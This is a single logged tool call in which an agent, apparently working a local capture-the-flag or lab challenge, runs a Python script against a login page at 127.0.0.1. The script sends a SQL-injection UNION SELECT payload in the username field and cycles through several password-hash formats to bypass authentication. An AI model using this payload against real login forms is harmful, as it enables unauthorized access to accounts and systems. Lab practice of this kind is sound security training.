# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse\npw='zzz'\nvariants={\n 'md5':hashlib.md5(pw.encode()).hexdigest(),\n 'sha1_32':hashlib.sha1(pw.encode()).hexdigest()[:32],\n 'md5md5':hashlib.md5(hashlib.md5(pw.encode()).hexdigest().encode()).hexdigest(),\n 'md5_upper':hashlib.md5(pw.encode()).hexdigest().upper(),\n 'sha256_32':hashlib.sha256(pw.encode()).hexdigest()[:32],\n 'plain':pw,\n}\nfor name,v in variants.items():\n    u=f\"xxx' UNION SELECT '{v}'-- -\"\n    data=urllib.parse.urlencode({'username':u,'password':pw,'submit':'submit'}).encode()\n    r=urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10)\n    body=r.read().decode()\n    print(name, body)\nEOF"},"identifier":"union_hash_variants"}
```

